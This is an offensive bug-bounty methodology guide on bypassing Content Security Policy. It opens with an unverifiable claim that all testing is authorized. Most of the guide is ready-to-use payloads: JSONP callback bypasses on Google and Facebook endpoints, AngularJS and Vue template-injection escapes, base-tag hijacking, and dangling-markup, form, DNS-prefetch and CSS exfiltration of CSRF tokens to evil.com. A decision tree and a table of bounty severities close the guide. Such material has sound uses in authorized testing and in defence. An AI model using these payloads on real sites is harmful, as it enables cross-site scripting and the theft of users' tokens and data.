# Content Security Policy (CSP) Bypass — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **CSP in Report-Only Mode** — `Content-Security-Policy-Report-Only` does not enforce, only reports
2. **Overly Permissive script-src** — `'unsafe-inline'`, `'unsafe-eval'`, wildcard domains
3. **JSONP Endpoints on Allowed Domains** — Callback parameters on CSP-whitelisted origins
4. **Trusted CDN Hosting** — cdnjs, unpkg, jsdelivr, Google CDN on allowlist → attacker uploads exploit there
5. **Angular/Vue on Allowed CDN** — Template injection bypasses CSP via framework evaluation
6. **Missing Directives** — No `default-src`, missing `base-uri`, missing `object-src`
7. **Nonce Reuse** — Same nonce across requests or predictable nonce generation
8. **CSP via Meta Tag** — `<meta http-equiv="Content-Security-Policy">` can be injected/overridden
9. **Dangling Markup** — Unclosed tags that capture page content
10. **Path-Based Allowlisting** — `script-src https://cdn.example.com/libs/` bypassable via path traversal
11. **Wildcard Subdomains** — `*.example.com` trusts all subdomains including attacker-controlled ones
12. **Missing form-action** — No restriction on form submission targets
13. **Missing frame-ancestors** — Clickjacking possible despite other CSP directives

## CSP Analysis Methodology

### Step 1: Extract and Parse CSP
```
# Get CSP header
curl -sI https://target.com | grep -i 'content-security-policy'

# Check for report-only (NOT enforced)
curl -sI https://target.com | grep -i 'content-security-policy-report-only'

# Check for CSP in meta tag (can be overridden if HTML injection exists)
curl -s https://target.com | grep -i 'content-security-policy'
```

### Step 2: Identify Weak Directives

**Dangerous directive values:**
```
'unsafe-inline'     → inline scripts/styles allowed, XSS trivial
'unsafe-eval'       → eval(), setTimeout('string'), new Function() allowed
'unsafe-hashes'     → specific inline event handlers allowed
*                   → any source allowed
data:               → data: URIs allowed (script/style injection)
blob:               → blob: URIs allowed
https:              → any HTTPS source (too broad)
http:               → any HTTP source (MitM + injection)
'strict-dynamic'    → trusts scripts loaded by already-trusted scripts
```

**Missing critical directives:**
```
# If default-src is missing and specific directive is missing → no restriction
# No base-uri → base tag hijacking possible
# No form-action → form submissions unrestricted
# No frame-ancestors → clickjacking possible
# No object-src → Flash/Java plugin execution
```

### Step 3: JSONP Callback Bypass

If CSP allows a domain with JSONP endpoints:
```
script-src https://accounts.google.com
```

Bypass via JSONP callback:
```html
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert(1)//"></script>
```

**Common JSONP endpoints on popular CSP-allowed domains:**
```
# Google
https://accounts.google.com/o/oauth2/revoke?callback=PAYLOAD
https://www.google.com/complete/search?client=chrome&q=hello&callback=PAYLOAD

# Facebook
https://graph.facebook.com/?callback=PAYLOAD

# YouTube
https://www.youtube.com/oembed?url=http://www.youtube.com/watch?v=XXXXX&format=json&callback=PAYLOAD

# Google Maps
https://maps.googleapis.com/maps/api/js?callback=PAYLOAD

# Twitter (CDN)
https://platform.twitter.com/widgets/PAYLOAD
```

### Step 4: CDN-Based Bypass

**Exploit trusted CDN hosting:**
```
# If CSP allows cdnjs.cloudflare.com:
script-src https://cdnjs.cloudflare.com

# Upload exploit via cdnjs (or find existing vulnerable library)
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.1/angular.js"></script>
<div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>
```

**Specific CDN bypasses:**
```
# unpkg.com — serves any npm package
<script src="https://unpkg.com/malicious-package@1.0.0/exploit.js"></script>

# jsdelivr — serves any GitHub/npm file
<script src="https://cdn.jsdelivr.net/npm/malicious-package@1.0.0/exploit.js"></script>

# Google CDN — specific library versions with known gadgets
<script src="https://www.gstatic.com/..."></script>
```

### Step 5: Angular/Vue Template Injection Bypass

**AngularJS (versions with CSP bypass):**
```html
<!-- If angular.js is on CSP-allowed domain: -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>

<!-- Angular 1.0.x - 1.1.x: -->
<div ng-app ng-csp>
  {{constructor.constructor('alert(1)')()}}
</div>

<!-- Angular 1.2.x - 1.5.x (sandbox bypass): -->
<div ng-app ng-csp>
  {{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//')}}
</div>

<!-- Angular 1.6.x+: -->
<div ng-app ng-csp>
  {{$eval.constructor('alert(1)')()}}
</div>
```

**Vue.js CSP bypass:**
```html
<!-- Vue 2 with CSP: -->
<div id="app">{{ _c.constructor('alert(1)')() }}</div>
<script src="https://cdn.jsdelivr.net/npm/vue@2"></script>
<script>new Vue({el:'#app'})</script>

<!-- Vue 3 expression injection: -->
<div v-html="'<img src=x onerror=alert(1)>'"></div>
```

### Step 6: Base Tag Hijacking

If CSP has no `base-uri` directive:
```html
<!-- Inject base tag to redirect relative script loads -->
<base href="https://evil.com/">

<!-- All relative script sources now load from evil.com -->
<!-- If page has: <script src="/js/app.js"> -->
<!-- It now loads: https://evil.com/js/app.js -->
```

### Step 7: Dangling Markup Injection

When you can inject HTML but CSP blocks script execution:
```html
<!-- Capture form tokens via dangling markup -->
<img src='https://evil.com/steal?data=
<!-- Everything until the next matching quote is sent as the URL parameter -->
<!-- If a CSRF token or other secret appears before the next ' in the HTML... -->
```

**Form-based exfiltration (no form-action directive):**
```html
<form action="https://evil.com/steal" method="POST">
  <button type="submit">Click me</button>
</form>
<!-- If page has auto-filled sensitive data in form fields, it's submitted to attacker -->
```

### Step 8: DNS Prefetch Exfiltration

If CSP blocks all network requests but allows DNS:
```html
<!-- Some browsers still resolve DNS for prefetch regardless of CSP -->
<link rel="dns-prefetch" href="//STOLEN-DATA.evil.com">

<!-- Exfiltrate data character by character via DNS: -->
<link rel="dns-prefetch" href="//a.evil.com">
<link rel="dns-prefetch" href="//d.evil.com">
<link rel="dns-prefetch" href="//m.evil.com">
<!-- Monitor DNS logs on evil.com for the exfiltrated characters -->
```

### Step 9: Nonce Bypass Techniques

**Nonce reuse/prediction:**
```
# If nonce is static across requests:
# 1. Fetch page, extract nonce from any <script nonce="XXXXX">
# 2. Use same nonce in injected script tag
<script nonce="KNOWN_NONCE">alert(1)</script>
```

**Nonce via script gadget with strict-dynamic:**
```html
<!-- If CSP has 'strict-dynamic' + nonce: -->
<!-- A nonce'd script can dynamically load any other script -->
<script nonce="VALID">
  var s = document.createElement('script');
  s.src = 'https://evil.com/exploit.js';
  document.body.appendChild(s);
</script>
```

**Script injection via nonce'd element:**
```html
<!-- If you can inject into an existing nonce'd script block: -->
<!-- Original: <script nonce="X">var x = "USER_INPUT";</script> -->
<!-- Payload: ";alert(1);// -->
```

### Step 10: Style-Based Exfiltration (CSS Injection)

If `style-src 'unsafe-inline'` or attacker-controlled CSS:
```css
/* Exfiltrate CSRF token character by character */
input[name="csrf"][value^="a"] { background: url(https://evil.com/steal?c=a); }
input[name="csrf"][value^="b"] { background: url(https://evil.com/steal?c=b); }
input[name="csrf"][value^="c"] { background: url(https://evil.com/steal?c=c); }
/* ... for each possible character */

/* Exfiltrate with attribute selectors */
input[type="hidden"][value^="token_"] { background: url(https://evil.com/?prefix=token_); }
```

### Step 11: Object/Embed Bypass

If `object-src` is not restricted:
```html
<!-- Flash-based bypass (legacy) -->
<object data="https://evil.com/exploit.swf" type="application/x-shockwave-flash">
  <param name="AllowScriptAccess" value="always">
</object>

<!-- PDF-based JavaScript execution -->
<embed src="https://evil.com/exploit.pdf" type="application/pdf">
```

### Step 12: Meta Tag CSP Override

If HTML injection is possible before the CSP meta tag:
```html
<!-- Inject a permissive CSP meta tag BEFORE the real one -->
<meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-inline' 'unsafe-eval'">
<!-- The first meta CSP wins in some browsers -->
```

## CSP Bypass Decision Tree

```
1. Is CSP in report-only mode?
   YES → CSP is not enforced, standard XSS works
   
2. Does script-src have 'unsafe-inline'?
   YES → Standard inline XSS works
   
3. Does script-src have 'unsafe-eval'?
   YES → eval-based payloads work (setTimeout, setInterval, Function constructor)
   
4. Are JSONP endpoints on allowed domains?
   YES → JSONP callback bypass
   
5. Is a JS framework (Angular/Vue) on an allowed CDN?
   YES → Template injection bypass
   
6. Can you inject a base tag (no base-uri)?
   YES → Redirect relative script loads
   
7. Is nonce reused or predictable?
   YES → Nonce reuse bypass
   
8. Does CSP have 'strict-dynamic'?
   YES → Inject via already-trusted script's dynamic load
   
9. Can you inject CSS (style-src 'unsafe-inline')?
   YES → CSS exfiltration of tokens/data
   
10. No script execution possible?
    → Dangling markup, form-action hijacking, DNS prefetch exfiltration
```

## Bounty Optimization

**Critical:**
- Full CSP bypass leading to XSS on sensitive domain
- CSP bypass + stored XSS combo

**High:**
- JSONP/CDN-based CSP bypass with concrete impact
- Nonce prediction/reuse enabling script execution

**Medium:**
- CSS injection for token exfiltration
- Base-tag hijacking with relative script loads
- Form-action hijacking for credential theft

**Low:**
- CSP report-only mode (informational)
- Missing base-uri without immediate exploit path
- Theoretical bypasses without working PoC

## References
- CSP bypass via JSONP on Google domains
- AngularJS sandbox escape history (versions 1.0–1.6)
- CDN-based bypass using unpkg/jsdelivr
- Dangling markup techniques from PortSwigger research
- CSS exfiltration via attribute selectors
- Strict-dynamic bypass patterns
